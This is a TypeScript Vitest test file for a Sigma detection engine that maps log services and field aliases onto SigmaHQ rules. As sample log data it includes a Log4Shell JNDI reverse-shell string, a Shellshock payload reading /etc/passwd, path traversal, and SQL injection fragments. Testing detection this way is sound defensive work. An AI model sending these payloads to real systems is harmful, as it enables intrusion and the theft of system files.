import { describe, it, expect, vi } from 'vitest';
import { readFileSync } from 'fs';

vi.mock('../../../database/connection.js', () => ({ db: {} }));

import { SigmaDetectionEngine, type LogEntry } from '../../../modules/sigma/detection-engine.js';
import { SigmaParser } from '../../../modules/sigma/parser.js';
import { createResolver, mappedLog, type AliasRow, type MappingRow } from '../../../modules/sigma/logsource/resolver.js';
import { suggestForService } from '../../../modules/sigma/logsource/suggestions.js';
import type { ParsedSigmaRule } from '../../../modules/sigma/types.js';

const NOW = new Date('2026-12-22T12:00:00Z');
const PAST = new Date('2026-12-01T00:00:00Z');
const FUTURE = new Date('2026-12-23T00:00:00Z');

function sigmahq(name: string): ParsedSigmaRule {
  const url = new URL(`../../fixtures/sigmahq/rules/${name}.yml`, import.meta.url);
  return SigmaParser.parse(readFileSync(url, 'utf8')).rule!;
}

const rule = (logsource: object, detection: object): ParsedSigmaRule =>
  ({ id: 'r', title: 't', level: 'high', status: 'stable', logsource, detection }) as ParsedSigmaRule;

const map = (servicePattern: string, target: Partial<MappingRow>, quietUntil: Date | null = null): MappingRow => ({
  servicePattern, product: null, category: null, service: null, quietUntil, ...target,
});

/** The mappings a suggestion for this service would create. */
const suggested = (service: string, keys: string[] = []): MappingRow[] =>
  suggestForService(service, keys)!.targets.map((t) => map(service, t));

function run(r: ParsedSigmaRule, log: LogEntry, mappings: MappingRow[], aliases: AliasRow[] = []) {
  const resolver = createResolver(mappings, aliases, NOW);
  return SigmaDetectionEngine.matchRule(r, log, undefined, undefined, mappedLog(resolver, log));
}

const log = (service: string, metadata: Record<string, unknown> = {}, message = 'event'): LogEntry => ({
  service, level: 'info', message, metadata,
});

describe('a mapping adds and never removes a match', () => {
  const r = rule({ category: 'webserver' }, {
    selection: { 'message|contains': 'attack' },
    filter: { 'cs-host': 'trusted' },
    condition: 'selection and not filter',
  });

  it('keeps a match that happens today, even when an alias would now filter it out', () => {
    const entry = log('webserver', { http_host: 'trusted' }, 'attack');
    const before = SigmaDetectionEngine.matchRule(r, entry);
    const after = run(r, entry, [map('webserver', { category: 'webserver' })]);
    expect(before).not.toBeNull();
    expect({ ...after, matchedAt: null }).toEqual({ ...before, matchedAt: null });
  });

  it('applies the filter through the alias where the rule did not fire before', () => {
    const entry = log('nginx', { http_host: 'trusted' }, 'attack');
    expect(run(r, entry, [map('nginx', { category: 'webserver' })])).toBeNull();
    expect(run(r, log('nginx', {}, 'attack'), [map('nginx', { category: 'webserver' })])).not.toBeNull();
  });

  it('changes nothing for services nobody mapped', () => {
    const entry = log('api', { http_method: 'GET', user_agent: 'sqlmap/1.7' });
    expect(run(sigmahq('web_susp_useragents'), entry, [map('nginx', { category: 'webserver' })])).toBeNull();
    expect(mappedLog(createResolver([map('nginx', { category: 'webserver' })], [], NOW), entry)).toBeUndefined();
  });

  it('a rule for another source costs an unmapped log nothing but the comparison', () => {
    const resolver = createResolver([map('nginx', { category: 'webserver' })], [], NOW);
    const read = vi.spyOn(SigmaDetectionEngine, 'flatten');
    const untouched = rule({ product: 'windows', category: 'process_creation' }, {});
    Object.defineProperty(untouched, 'detection', { get: () => { throw new Error('evaluated'); } });
    const errors: string[] = [];
    const entry = log('billing');
    expect(SigmaDetectionEngine.matchRule(untouched, entry, undefined, (_id, m) => errors.push(m), mappedLog(resolver, entry))).toBeNull();
    expect(errors).toEqual([]);
    expect(read).not.toHaveBeenCalled();
    // One that does apply is evaluated.
    Object.defineProperty(untouched, 'logsource', { value: { service: 'billing' } });
    SigmaDetectionEngine.matchRule(untouched, entry, undefined, (_id, m) => errors.push(m), mappedLog(resolver, entry));
    expect(errors).toEqual(['evaluated']);
  });

  it('matches wildcard patterns without caring about capitals', () => {
    const entry = log('Nginx-edge', {}, 'GET /x ${jndi:ldap://203.0.113.9/Basic/ReverseShell/x}');
    expect(run(sigmahq('web_jndi_exploit'), entry, [map('nginx*', { category: 'webserver' })])).not.toBeNull();
  });
});

describe('real SigmaHQ rules with the suggested mappings', () => {
  const cases: Array<[string, string, Record<string, unknown>, string?]> = [
    // LogTide's own nginx parser field names
    ['web_susp_useragents', 'nginx', { user_agent: 'sqlmap/1.7', http_method: 'GET' }],
    ['web_path_traversal_exploitation_attempt', 'nginx', { http_path: '/a', http_query: 'f=../../../etc/passwd' }],
    ['web_source_code_enumeration', 'apache', { http_path: '/.git/config' }],
    ['web_nginx_core_dump', 'nginx-edge', {}, 'worker process 12 exited on signal 6 (core dumped)'],
    ['web_apache_segfault', 'apache2', {}, 'child pid 3456 exit signal Segmentation fault (11)'],
    ['lnx_shellshock', 'sshd', {}, 'User-Agent: () { :; }; /bin/cat /etc/passwd'],
    ['lnx_auditd_audio_capture', 'auditd', { type: 'EXECVE', a0: 'arecord', a1: '-vv', a2: '-fdat' }],
    ['proc_creation_win_certreq_download', 'sysmon', { EventID: 1, 'process.executable': 'C:\\Windows\\System32\\certreq.exe', 'process.command_line': 'certreq -post -config http://x/y c:\\a' }],
    ['aws_cloudtrail_disable_logging', 'cloudtrail', { eventSource: 'cloudtrail.amazonaws.com', eventName: 'StopLogging' }],
    ['aws_cloudtrail_console_login_success_without_mfa', 'aws-cloudtrail', {
      detail: { eventName: 'ConsoleLogin', additionalEventData: { MFAUsed: 'NO' }, responseElements: { ConsoleLogin: 'Success' } },
    }],
  ];

  it.each(cases)('%s on %s', (name, service, metadata, message) => {
    const entry = log(service, metadata, message);
    expect(SigmaDetectionEngine.matchRule(sigmahq(name), entry)).toBeNull();
    expect(run(sigmahq(name), entry, suggested(service))).not.toBeNull();
  });

  it('records the rule field names it found through aliases', () => {
    const entry = log('nginx', { user_agent: 'sqlmap/1.7' });
    const match = run(sigmahq('web_susp_useragents'), entry, suggested('nginx'))!;
    expect(match.matchedFields).toEqual({ 'cs-user-agent': 'sqlmap/1.7' });
    expect(match.aliased).toEqual({ 'cs-user-agent': 'sqlmap/1.7' });
  });

  it('prefers the exact field name over an alias', () => {
    const entry = log('nginx', { 'cs-user-agent': 'curl/8', user_agent: 'sqlmap/1.7' });
    expect(run(sigmahq('web_susp_useragents'), entry, suggested('nginx'))).toBeNull();
  });

  it('does not run a Sysmon network rule on a process creation event', () => {
    const r = rule({ product: 'windows', category: 'network_connection' }, {
      selection: { 'Image|endswith': '\\cmd.exe' }, condition: 'selection',
    });
    const event = (EventID: number) => log('sysmon', { EventID, Image: 'C:\\cmd.exe' });
    expect(run(r, event(1), suggested('sysmon'))).toBeNull();
    expect(run(r, event(3), suggested('sysmon'))).not.toBeNull();
  });

  it('reads a URL and its query from two fields', () => {
    const r = rule({ category: 'webserver' }, { selection: { 'cs-uri-query|contains': 'union select' }, condition: 'selection' });
    const nginx = [map('nginx', { category: 'webserver' })];
    for (const fields of [
      { http_path: '/a', http_query: 'q=union select' }, { path: '/a', query_string: 'q=union select' },
      { uri: '/a', query_string: 'q=union select' }, { uri: '/a', args: 'q=union select' }, { url: '/a', query: 'q=union select' },
      { uri: '/a?q=union select' }, { url: '/a?q=union select' }, { uri: '/a?q=union select', args: '' },
    ]) {
      expect([fields, run(r, log('nginx', fields), nginx) !== null]).toEqual([fields, true]);
    }
    expect(run(r, log('nginx', { uri: '/a', args: 'q=1' }), nginx)).toBeNull();
  });

  it('knows servers by name, and not what only sounds like one', () => {
    for (const name of ['traefik', 'caddy-1', 'edge-haproxy', 'iis', 'prod_iis']) {
      expect(suggestForService(name, [])?.targets).toContainEqual({ category: 'webserver' });
    }
    expect(suggestForService('iis', [])?.targets).toContainEqual({ service: 'iis' });
    for (const name of ['apache-kafka', 'apache_airflow', 'ssh-key-manager', 'nginx-exporter', 'pg-backup']) {
      expect([name, suggestForService(name, [])]).toEqual([name, null]);
    }
    expect(suggestForService('apache-prod', [])).toMatchObject({ kind: 'apache' });
    expect(suggestForService('sshd', [])).toMatchObject({ kind: 'sshd' });
  });

  it('suggests nothing for a service it does not know', () => {
    expect(suggestForService('billing-api', ['user_id'])).toBeNull();
  });

  it('recognizes sources by their fields too', () => {
    expect(suggestForService('edge', ['http_method', 'http_path', 'http_status', 'user_agent', 'client_ip'])).toMatchObject({ kind: 'webserver', reason: 'fields' });
    expect(suggestForService('trail', ['eventName', 'eventSource', 'awsRegion'])).toMatchObject({ kind: 'cloudtrail', reason: 'fields' });
  });

  it('covers PostgreSQL keyword rules', () => {
    expect(suggestForService('postgres-main', [])!.targets).toEqual(
      expect.arrayContaining([{ category: 'database' }, { product: 'sql', category: 'application' }])
    );
  });
});

describe('aliases of the organization', () => {
  const r = rule({ category: 'webserver' }, { selection: { 'c-ip': '203.0.113.7' }, condition: 'selection' });
  const mappings = [map('nginx', { category: 'webserver' })];
  const own = (aliases: string[], extra: Partial<AliasRow> = {}): AliasRow => ({
    field: 'c-ip', aliases, servicePattern: null, projectScoped: false, quietAliases: [], quietUntil: null, ...extra,
  });

  it('replace the built-in ones, and an empty list switches them off', () => {
    expect(run(r, log('nginx', { real_ip: '203.0.113.7' }), mappings, [own(['real_ip'])])).not.toBeNull();
    expect(run(r, log('nginx', { client_ip: '203.0.113.7' }), mappings, [own(['real_ip'])])).toBeNull();
    expect(run(r, log('nginx', { client_ip: '203.0.113.7' }), mappings, [own([])])).toBeNull();
  });

  it('the most specific row wins', () => {
    const rows = [own(['a']), own(['b'], { servicePattern: 'nginx' })];
    expect(run(r, log('nginx', { a: '203.0.113.7' }), mappings, rows)).toBeNull();
    expect(run(r, log('nginx', { b: '203.0.113.7' }), mappings, rows)).not.toBeNull();
  });

  it('do nothing on a service without a mapping', () => {
    expect(run(r, log('other', { real_ip: '203.0.113.7' }), mappings, [own(['real_ip'], { servicePattern: 'other' })])).toBeNull();
  });
});

describe('the quiet period of a new mapping', () => {
  const jndi = () => sigmahq('web_jndi_exploit');
  const entry = log('nginx', {}, '${jndi:ldap://203.0.113.9/Basic/ReverseShell/x}');

  it('marks what only a new mapping finds', () => {
    expect(run(jndi(), entry, [map('nginx', { category: 'webserver' }, FUTURE)])!.quiet).toBe(true);
    expect(run(jndi(), entry, [map('nginx', { category: 'webserver' }, PAST)])!.quiet).toBeUndefined();
  });

  it('never quiets what an older mapping or today already finds', () => {
    const both = [map('nginx', { category: 'webserver' }, PAST), map('*', { category: 'webserver' }, FUTURE)];
    expect(run(jndi(), entry, both)!.quiet).toBeUndefined();
    const own = log('webserver', {}, '${jndi:ldap://203.0.113.9/Basic/ReverseShell/x}');
    expect(run(jndi(), own, [map('webserver', { category: 'webserver' }, FUTURE)])!.quiet).toBeUndefined();
  });

  it('marks what only a newly added alias finds', () => {
    const r = rule({ category: 'webserver' }, { selection: { 'c-ip': '203.0.113.7' }, condition: 'selection' });
    const aliases: AliasRow[] = [{ field: 'c-ip', aliases: ['client_ip', 'real_ip'], quietAliases: ['real_ip'], quietUntil: FUTURE, servicePattern: null, projectScoped: false }];
    const mappings = [map('nginx', { category: 'webserver' }, PAST)];
    expect(run(r, log('nginx', { real_ip: '203.0.113.7' }), mappings, aliases)!.quiet).toBe(true);
    expect(run(r, log('nginx', { client_ip: '203.0.113.7' }), mappings, aliases)!.quiet).toBeUndefined();
  });
});
